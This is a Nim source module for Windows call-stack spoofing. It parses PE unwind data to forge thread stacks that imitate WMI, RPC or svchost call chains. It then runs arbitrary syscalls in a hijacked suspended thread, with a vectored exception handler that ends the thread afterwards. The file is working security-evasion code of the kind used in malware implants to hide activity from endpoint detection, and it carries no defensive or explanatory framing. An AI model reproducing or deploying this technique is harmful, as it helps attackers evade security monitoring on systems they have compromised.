import winim
import tables
import stack_spoof_types
import call_stacks

var dllAddressMap = initTable[string, uint64]()
var selectedStackFrame: seq[HelperStackFrame] = @[]
var context: CONTEXT
var vehHandle: PVOID = nil

proc getImageBase(libraryName: string, requiresLoadLibrary: bool): bool =
  var imageBaseAddr: uint64 = 0

  if dllAddressMap.hasKey(libraryName):
    return true

  if requiresLoadLibrary:
    imageBaseAddr = cast[uint64](LoadLibraryA(libraryName))
    if imageBaseAddr == 0:
      when defined(DEBUG_MODE):
        echo "[!] Stack Spoof: Error loading library: ", libraryName
      return false

  if imageBaseAddr == 0:
    imageBaseAddr = cast[uint64](GetModuleHandle(libraryName))
    if imageBaseAddr == 0:
      when defined(DEBUG_MODE):
        echo "[!] Stack Spoof: Error getting handle to library: ", libraryName
      return false

  dllAddressMap[libraryName] = imageBaseAddr
  return true

proc calculateReturnAddress(indexToStackFrame: int): bool =
  var returnValue: bool = true
  try:
    var imageBaseAddr: uint64 = dllAddressMap[selectedStackFrame[indexToStackFrame].dllName]
    if imageBaseAddr == 0:
      returnValue = false
    else:
      selectedStackFrame[indexToStackFrame].returnAddress = imageBaseAddr + selectedStackFrame[indexToStackFrame].offset
  except:
    when defined(DEBUG_MODE):
      echo "[!] Stack Spoof: Error calculating return address: ", selectedStackFrame[indexToStackFrame].dllName
    returnValue = false
  return returnValue

proc calculateFunctionStackSize(pRuntimeFunction: PRUNTIME_FUNCTION, imageBase: DWORD64, indexToStackFrame: int): bool =
  var returnValue: bool = true
  var pUnwindInfo: ptr UNWIND_INFO = nil
  var unwindOperation: uint = 0
  var operationInfo: uint64 = 0
  var numberOfOpCode: int = 0
  var unwindDataIndex: int = 0
  var frameOffset: uint = 0
  var pRuntimeFunctionTemp: PRUNTIME_FUNCTION = nil
  var unwindCodeArrayCursor: ptr UNWIND_CODE = nil

  pUnwindInfo = cast[ptr UNWIND_INFO](imageBase + pRuntimeFunction.UnwindData)
  if cast[uint64](pRuntimeFunction) == 0:
    return false

  numberOfOpCode = cast[int](pUnwindInfo.countOfCodes)
  unwindCodeArrayCursor = addr(pUnwindInfo.unwindCode[0])

  while unwindDataIndex < numberOfOpCode:
    unwindOperation = unwindCodeArrayCursor[unwindDataIndex].innerStruct.unwindOp
    operationInfo = unwindCodeArrayCursor[unwindDataIndex].innerStruct.opInfo

    case cast[UNWIND_CODE_OPS](unwindOperation):
      of UWOP_PUSH_NONVOL:
        selectedStackFrame[indexToStackFrame].totalStackSize += 8
        if operationInfo == RBP_OP_INFO:
          selectedStackFrame[indexToStackFrame].pushRbp = true
          selectedStackFrame[indexToStackFrame].countOfCodes = cast[int](pUnwindInfo.countOfCodes)
          selectedStackFrame[indexToStackFrame].pushRbpIndex = unwindDataIndex + 1

      of UWOP_SAVE_NONVOL:
        unwindDataIndex += 1

      of UWOP_ALLOC_SMALL:
        selectedStackFrame[indexToStackFrame].totalStackSize += ((operationInfo * 8) + 8)

      of UWOP_ALLOC_LARGE:
        unwindDataIndex += 1
        frameOffset = unwindCodeArrayCursor[unwindDataIndex].frameOffset
        if operationInfo == 0:
          frameOffset *= 8
        else:
          unwindDataIndex += 1
          frameOffset += (unwindCodeArrayCursor[unwindDataIndex].frameOffset shl 16)
        selectedStackFrame[indexToStackFrame].totalStackSize += frameOffset

      of UWOP_SET_FPREG:
        selectedStackFrame[indexToStackFrame].setsFramePointer = true

      else:
        when defined(DEBUG_MODE):
          echo "[!] Stack Spoof: Unknown unwind code"
        return false

    unwindDataIndex += 1

  if (pUnwindInfo.flags and UNW_FLAG_CHAININFO) != 0:
    unwindDataIndex = cast[int](pUnwindInfo.countOfCodes)
    if (unwindDataIndex and 1) != 0:
      unwindDataIndex += 1
    pRuntimeFunctionTemp = cast[PRUNTIME_FUNCTION](addr(unwindCodeArrayCursor[unwindDataIndex]))
    return calculateFunctionStackSize(pRuntimeFunctionTemp, imageBase, indexToStackFrame)

  selectedStackFrame[indexToStackFrame].totalStackSize += 8
  return returnValue

proc calculateFunctionStackSizeWrapper(indexToStackFrame: int): bool =
  var returnValue: bool = false
  var pRuntimeFunction: PRUNTIME_FUNCTION = nil
  var pHistoryTable: PUNWIND_HISTORY_TABLE = nil
  var imageBase: DWORD64 = 0

  if selectedStackFrame[indexToStackFrame].returnAddress == 0:
    return returnValue

  pRuntimeFunction = RtlLookupFunctionEntry(
    cast[DWORD64](selectedStackFrame[indexToStackFrame].returnAddress),
    addr(imageBase),
    pHistoryTable
  )

  if pRuntimeFunction == nil:
    return returnValue

  returnValue = calculateFunctionStackSize(pRuntimeFunction, imageBase, indexToStackFrame)
  return returnValue

proc prepareRequiredLibraries(): bool =
  var returnValue: bool = true
  for seqIndex, helperStackValue in selectedStackFrame:
    if not getImageBase(helperStackValue.dllName, helperStackValue.requiresLoadLibrary):
      returnValue = false
      break
    if not calculateReturnAddress(seqIndex):
      returnValue = false
      break
    if not calculateFunctionStackSizeWrapper(seqIndex):
      returnValue = false
      break
  return returnValue

proc pushToStack(value: ULONG64): void =
  context.Rsp = cast[ULONG64](cast[uint64](context.Rsp) - 0x8)
  var AddressToWrite: PULONG64 = cast[PULONG64](context.Rsp)
  AddressToWrite[] = value

proc initializeFakeThreadStack(): void =
  var childSp: ULONG64 = 0
  var bPreviousFrameSetUWOP_SET_FPREG: bool = false

  pushToStack(0)

  for i in countdown(selectedStackFrame.len - 1, 0):
    if bPreviousFrameSetUWOP_SET_FPREG and selectedStackFrame[i].pushRbp:
      var diff = selectedStackFrame[i].countOfCodes - selectedStackFrame[i].pushRbpIndex
      var tmpStackSizeCounter: int = 0
      for j in countup(0, diff - 1):
        pushToStack(0x0)
        tmpStackSizeCounter += 0x8
      pushToStack(childSp)
      context.Rsp -= cast[DWORD64](selectedStackFrame[i].totalStackSize - cast[uint64]((tmpStackSizeCounter + 0x8)))
      var fakeRetAddress: PULONG64 = cast[PULONG64](context.Rsp)
      fakeRetAddress[] = cast[ULONG64](selectedStackFrame[i].returnAddress)
      bPreviousFrameSetUWOP_SET_FPREG = false
    else:
      context.Rsp -= cast[DWORD64](selectedStackFrame[i].totalStackSize)
      var fakeRetAddress: PULONG64 = cast[PULONG64](context.Rsp)
      fakeRetAddress[] = cast[ULONG64](selectedStackFrame[i].returnAddress)

    if selectedStackFrame[i].setsFramePointer:
      childSp = context.Rsp
      childSp += 0x8
      bPreviousFrameSetUWOP_SET_FPREG = true

proc vehCallback(exceptionInfo: PEXCEPTION_POINTERS): LONG {.stdcall.} =
  var exceptionCode: ULONG = exceptionInfo.ExceptionRecord.ExceptionCode
  if exceptionCode != STATUS_ACCESS_VIOLATION:
    return EXCEPTION_CONTINUE_SEARCH

  if exceptionCode == STATUS_ACCESS_VIOLATION:
    when defined(DEBUG_MODE):
      echo "[+] Stack Spoof: VEH callback triggered, redirecting to RtlExitUserThread"
    exceptionInfo.ContextRecord.Rip = cast[DWORD64](GetProcAddress(GetModuleHandleA("ntdll"), "RtlExitUserThread"))
    exceptionInfo.ContextRecord.Rcx = 0
    return EXCEPTION_CONTINUE_EXECUTION

  return EXCEPTION_CONTINUE_EXECUTION

proc setCallStackProfile*(profile: CallStackProfile): bool =
  case profile:
    of WMI_PROFILE:
      selectedStackFrame = wmiCallStack
      when defined(DEBUG_MODE):
        echo "[+] Stack Spoof: WMI call stack profile selected"
    of RPC_PROFILE:
      selectedStackFrame = rpcCallStack
      when defined(DEBUG_MODE):
        echo "[+] Stack Spoof: RPC call stack profile selected"
    of SVCHOST_PROFILE:
      selectedStackFrame = svchostCallStack
      when defined(DEBUG_MODE):
        echo "[+] Stack Spoof: Svchost call stack profile selected"

  if not prepareRequiredLibraries():
    when defined(DEBUG_MODE):
      echo "[!] Stack Spoof: Failed to prepare required libraries"
    return false

  when defined(DEBUG_MODE):
    echo "[+] Stack Spoof: Call stack profile initialized successfully"
  return true

proc dummyFunction(lpParam: LPVOID): DWORD {.stdcall.} =
  return 0

proc executeSpoofedSyscall*(
  syscallAddr: pointer,
  arg1: uint64 = 0,
  arg2: uint64 = 0,
  arg3: uint64 = 0,
  arg4: uint64 = 0
): NTSTATUS =
  var dwThreadId: DWORD = 0
  var hThread: HANDLE = 0

  hThread = CreateThread(NULL, MAX_STACK_SIZE, dummyFunction, cast[LPVOID](0), CREATE_SUSPENDED, addr dwThreadId)
  if hThread == 0:
    when defined(DEBUG_MODE):
      echo "[!] Stack Spoof: Failed to create suspended thread"
    return cast[NTSTATUS](-1)

  context.ContextFlags = CONTEXT_FULL
  if GetThreadContext(hThread, addr context) == FALSE:
    when defined(DEBUG_MODE):
      echo "[!] Stack Spoof: Failed to get thread context"
    CloseHandle(hThread)
    return cast[NTSTATUS](-1)

  initializeFakeThreadStack()

  context.Rcx = arg1
  context.Rdx = arg2
  context.R8 = arg3
  context.R9 = arg4
  context.Rip = cast[DWORD64](syscallAddr)

  if SetThreadContext(hThread, addr context) == FALSE:
    when defined(DEBUG_MODE):
      echo "[!] Stack Spoof: Failed to set thread context"
    CloseHandle(hThread)
    return cast[NTSTATUS](-1)

  if vehHandle == nil:
    vehHandle = AddVectoredExceptionHandler(1, cast[PVECTORED_EXCEPTION_HANDLER](vehCallback))
    if cast[uint64](vehHandle) == 0:
      when defined(DEBUG_MODE):
        echo "[!] Stack Spoof: Failed to add VEH handler"
      CloseHandle(hThread)
      return cast[NTSTATUS](-1)

  when defined(DEBUG_MODE):
    echo "[+] Stack Spoof: Executing spoofed syscall"

  if ResumeThread(hThread) == -1:
    when defined(DEBUG_MODE):
      echo "[!] Stack Spoof: Failed to resume thread"
    CloseHandle(hThread)
    return cast[NTSTATUS](-1)

  discard WaitForSingleObject(hThread, INFINITE)
  CloseHandle(hThread)

  when defined(DEBUG_MODE):
    echo "[+] Stack Spoof: Syscall executed successfully"

  return cast[NTSTATUS](0)

proc cleanupStackSpoof*(): void =
  if vehHandle != nil:
    RemoveVectoredExceptionHandler(vehHandle)
    vehHandle = nil
  dllAddressMap.clear()
  selectedStackFrame.setLen(0)
